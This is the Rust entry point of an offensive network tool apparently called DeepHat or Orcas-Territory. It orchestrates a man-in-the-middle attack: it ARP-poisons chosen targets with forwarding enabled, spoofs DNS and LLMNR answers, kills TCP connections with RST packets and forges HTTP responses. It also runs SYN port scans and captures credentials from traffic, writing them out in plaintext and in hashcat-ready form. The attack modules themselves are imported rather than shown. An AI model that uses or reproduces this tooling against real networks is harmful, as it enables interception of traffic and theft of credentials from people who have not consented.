//! DeepHat — Main entry point
//!
//! capture → decode → analysis + credential vault + attacks → storage + TUI + API

use std::sync::atomic::Ordering;
use std::sync::Arc;
use std::time::Instant;

use clap::Parser;
use tokio::sync::RwLock;
use tracing::{error, info};

use deephat::analysis::credential_vault::CredentialVault;
use deephat::analysis::intelligence::IntelligenceEngine;
use deephat::api::server::{self, AppState};
use deephat::attack::dns_spoof::DnsSpoofer;
use deephat::attack::http_forge::HttpForger;
use deephat::attack::llmnr::LlmnrPoisoner;
use deephat::attack::rst_kill::RstKiller;
use deephat::attack::AttackSet;
use deephat::capture::engine::CaptureEngine;
use deephat::config::DeepHatConfig;
use deephat::mode::{self, Mode};
use deephat::net::arp::ArpSpoofer;
use deephat::net::raw::Injector;
use deephat::protocol::decoder::ProtocolDecoder;
use deephat::storage::parquet_writer::ParquetStorage;
use deephat::tui::app::{self, TuiState};
use deephat::types::*;

#[derive(Parser)]
#[command(name = "orcas-territory", version, about = "🐋 Orcas-Territory by Khajumsanjog")]
struct Cli {
    /// Operating mode.
    #[arg(long, value_enum, default_value = "passive")]
    mode: Mode,

    /// Gateway IP (required for --mode spoof).
    #[arg(long)]
    gateway: Option<String>,

    /// Target IP, repeatable (required for --mode spoof).
    #[arg(long = "target")]
    targets: Vec<String>,

    /// Answer spoofed DNS/LLMNR with this IP.
    #[arg(long)]
    spoof_host: Option<String>,

    /// Domain filter for DNS spoofing, repeatable. Empty means all.
    #[arg(long = "spoof-domain")]
    spoof_domains: Vec<String>,

    /// Kill TCP connections on this port (0 = all).
    #[arg(long)]
    rst_port: Option<u16>,

    /// Forge every HTTP GET with this file as the body.
    #[arg(long)]
    forge_body: Option<String>,

    /// Only forge for these hosts, repeatable.
    #[arg(long = "forge-host")]
    forge_hosts: Vec<String>,

    /// Scan a target's ports at startup and exit.
    #[arg(long)]
    scan: Option<String>,

    /// Network interface to capture on (e.g. en0, eth0).
    #[arg(short, long, default_value = "en0")]
    interface: String,

    /// BPF filter expression (e.g. "tcp port 80").
    #[arg(short, long)]
    filter: Option<String>,

    /// Config file path.
    #[arg(short, long)]
    config: Option<String>,

    /// Disable TUI (headless mode).
    #[arg(long)]
    no_tui: bool,

    /// Disable REST/GraphQL API & Web Dashboard.
    #[arg(long)]
    no_api: bool,

    /// API port.
    #[arg(long, default_value = "8080")]
    port: u16,

    /// List available network interfaces and exit.
    #[arg(long)]
    list_interfaces: bool,

    /// Append every captured credential to this file.
    #[arg(long)]
    save_creds: Option<String>,

    /// Append hashcat-ready lines to this file.
    #[arg(long)]
    hashcat_out: Option<String>,
}

#[tokio::main]
async fn main() -> anyhow::Result<()> {
    tracing_subscriber::fmt()
        .with_env_filter(
            tracing_subscriber::EnvFilter::try_from_default_env()
                .unwrap_or_else(|_| "deephat=info".into()),
        )
        .init();

    let cli = Cli::parse();

    if cli.list_interfaces {
        match CaptureEngine::list_interfaces() {
            Ok(ifaces) => {
                println!("Available network interfaces:");
                println!("{:<20} {:<40} {}", "Name", "Addresses", "Description");
                println!("{}", "─".repeat(80));
                for iface in ifaces {
                    println!("{:<20} {:<40} {}", iface.name, iface.addresses.join(", "), iface.description);
                }
            }
            Err(e) => {
                error!("Failed to list interfaces: {}", e);
                std::process::exit(1);
            }
        }
        return Ok(());
    }

    if let Some(target) = cli.scan.clone() {
        let ip = mode::parse_ip(&target)?;
        let ports: Vec<u16> = (1..=1024).collect();
        println!("Scanning {} (top 1024)", ip);
        let open = deephat::net::scan::syn_scan(
            &cli.interface,
            ip,
            &ports,
            std::time::Duration::from_secs(6),
        )?;
        for p in &open {
            let b = deephat::net::scan::banner(ip, *p).unwrap_or_default();
            let first = b.lines().next().unwrap_or("");
            println!("  {:5}/tcp open   {}", p, first.chars().take(80).collect::<String>());
        }
        println!("{} open port(s)", open.len());
        return Ok(());
    }

    let mut config = DeepHatConfig::load(cli.config.as_deref());
    config.capture.interface = cli.interface;
    config.capture.bpf_filter = cli.filter;
    config.api.port = cli.port;

    info!("DeepHat v{} starting", env!("CARGO_PKG_VERSION"));
    info!("Capture interface: {}", config.capture.interface);
    if let Some(ref f) = config.capture.bpf_filter {
        info!("BPF filter: {}", f);
    }

    let start_time = Instant::now();

    // ── Offensive layer ──────────────────────────────────────────────────
    let injector = Arc::new(Injector::open(&config.capture.interface)?);
    let mut attacks = AttackSet::new();
    let mut spoofer: Option<Arc<ArpSpoofer>> = None;

    if cli.mode != Mode::Passive {
        let answer = mode::parse_ip(cli.spoof_host.as_deref().unwrap_or("127.0.0.1"))?;

        if !cli.spoof_domains.is_empty() {
            attacks.dns = Some(DnsSpoofer::new(answer, cli.spoof_domains.clone()));
        }
        attacks.llmnr = Some(LlmnrPoisoner::new(answer));

        if let Some(port) = cli.rst_port {
            attacks.rst = Some(RstKiller::new(if port == 0 { None } else { Some(port) }));
        }

        if let Some(path) = cli.forge_body.clone() {
            let body = std::fs::read(&path)?;
            attacks.http = Some(HttpForger::new(
                "200 OK",
                body,
                "text/html; charset=utf-8",
                cli.forge_hosts.clone(),
            ));
        }

        if cli.mode == Mode::Spoof {
            let gw = mode::parse_ip(
                cli.gateway
                    .as_deref()
                    .ok_or_else(|| anyhow::anyhow!("--gateway required for spoof mode"))?,
            )?;
            if cli.targets.is_empty() {
                anyhow::bail!("at least one --target required for spoof mode");
            }
            let ips: Vec<_> = cli
                .targets
                .iter()
                .map(|t| mode::parse_ip(t))
                .collect::<anyhow::Result<_>>()?;

            mode::enable_forwarding()?;
            let s = Arc::new(ArpSpoofer::new(&config.capture.interface, gw, &ips)?);
            s.spawn(Arc::clone(&injector));
            spoofer = Some(s);
            info!("ARP poisoning {} target(s), forwarding enabled", ips.len());
        }

        attacks.enabled = true;
        info!(
            "Attacks armed: dns={} llmnr={} rst={} http={}",
            attacks.dns.is_some(),
            attacks.llmnr.is_some(),
            attacks.rst.is_some(),
            attacks.http.is_some()
        );
    }

    // ── Components ───────────────────────────────────────────────────────
    let capture_engine = Arc::new(CaptureEngine::new(config.capture.clone()));
    let decoder = Arc::new(ProtocolDecoder::new());

    let (vault, vault_rx) = CredentialVault::new();

    if let Some(path) = cli.save_creds.clone() {
        let mut rx = vault_rx.resubscribe();
        info!("Saving credentials to {}", path);
        tokio::spawn(async move {
            while let Ok(c) = rx.recv().await {
                let _ = CredentialVault::append_plain(&path, &c);
            }
        });
    }
    if let Some(path) = cli.hashcat_out.clone() {
        let mut rx = vault_rx.resubscribe();
        info!("Saving hashcat lines to {}", path);
        tokio::spawn(async move {
            while let Ok(c) = rx.recv().await {
                let _ = CredentialVault::append_hashcat(&path, &c);
            }
        });
    }

    let mut intelligence = IntelligenceEngine::new(&config.analysis, Arc::clone(&vault));
    let mut storage = ParquetStorage::new(config.storage.clone());

    let shared_packets: Arc<RwLock<Vec<DecodedPacket>>> = Arc::new(RwLock::new(Vec::new()));
    let shared_flows: Arc<RwLock<Vec<FlowRecord>>> = Arc::new(RwLock::new(Vec::new()));
    let shared_anomalies: Arc<RwLock<Vec<Anomaly>>> = Arc::new(RwLock::new(Vec::new()));
    let shared_stats: Arc<RwLock<CaptureStats>> = Arc::new(RwLock::new(CaptureStats::default()));

    let mut packet_rx = capture_engine.start().await?;

    // ── API ──────────────────────────────────────────────────────────────
    if !cli.no_api {
        let api_state = Arc::new(AppState {
            capture_engine: Arc::clone(&capture_engine),
            packets: Arc::clone(&shared_packets),
            flow_records: Arc::clone(&shared_flows),
            anomalies: Arc::clone(&shared_anomalies),
            stats: Arc::clone(&shared_stats),
            credentials: Arc::clone(&vault),
        });

        let api_config = config.api.clone();
        tokio::spawn(async move {
            if let Err(e) = server::start_server(&api_config, api_state).await {
                error!("API server error: {}", e);
            }
        });
        info!("Web Dashboard running at: http://localhost:{}", config.api.port);
    }

    // ── Pipeline ─────────────────────────────────────────────────────────
    let packets_ref = Arc::clone(&shared_packets);
    let flows_ref = Arc::clone(&shared_flows);
    let anomalies_ref = Arc::clone(&shared_anomalies);
    let stats_ref = Arc::clone(&shared_stats);
    let decoder_clone = Arc::clone(&decoder);

    // Cloned so both the task and the shutdown path can reach them.
    let injector_task = Arc::clone(&injector);
    let attack_hits = Arc::clone(&attacks.hit_count);

    let pipeline_handle = tokio::spawn(async move {
        let mut attacks = attacks;

        while let Some(raw_packet) = packet_rx.recv().await {
            let decoded = match decoder_clone.decode(&raw_packet.data, raw_packet.timestamp_ns) {
                Ok(d) => d,
                Err(e) => {
                    error!("Decode error: {}", e);
                    continue;
                }
            };

            let new_anomalies = intelligence.process(&decoded);
            attacks.on_packet(&decoded, &injector_task);
            storage.buffer_packet(&decoded);

            {
                let mut pkts = packets_ref.write().await;
                pkts.push(decoded);
                if pkts.len() > 10_000 {
                    let excess = pkts.len() - 10_000;
                    pkts.drain(0..excess);
                }
            }

            if !new_anomalies.is_empty() {
                let mut anomalies = anomalies_ref.write().await;
                anomalies.extend(new_anomalies);
            }

            {
                let mut flows = flows_ref.write().await;
                *flows = intelligence.active_flows();
            }
            {
                let mut stats = stats_ref.write().await;
                stats.packets_captured += 1;
                stats.bytes_captured += raw_packet.data.len() as u64;
                stats.active_flows = intelligence.flow_count() as u64;
                stats.anomalies_detected = intelligence.anomalies().len() as u64;
                stats.uptime_secs = start_time.elapsed().as_secs_f64();
            }
        }
    });

    // ── TUI or headless ──────────────────────────────────────────────────
    if !cli.no_tui {
        let tui_state = TuiState {
            packets: Arc::clone(&shared_packets),
            flows: Arc::clone(&shared_flows),
            anomalies: Arc::clone(&shared_anomalies),
            stats: Arc::clone(&shared_stats),
            vault: Arc::clone(&vault),
        };

        app::run_tui(tui_state).await?;
        capture_engine.stop();
    } else {
        info!("Running headless. Press Ctrl+C to stop.");
        tokio::signal::ctrl_c().await?;
        capture_engine.stop();
    }

    pipeline_handle.abort();
    info!("DeepHat shutting down — {} credentials captured", vault.len());

    if let Some(s) = &spoofer {
        s.stop();
        s.restore(&injector);
        mode::disable_forwarding();
    }
    info!("Attacks landed: {}", attack_hits.load(Ordering::Relaxed));

    Ok(())
}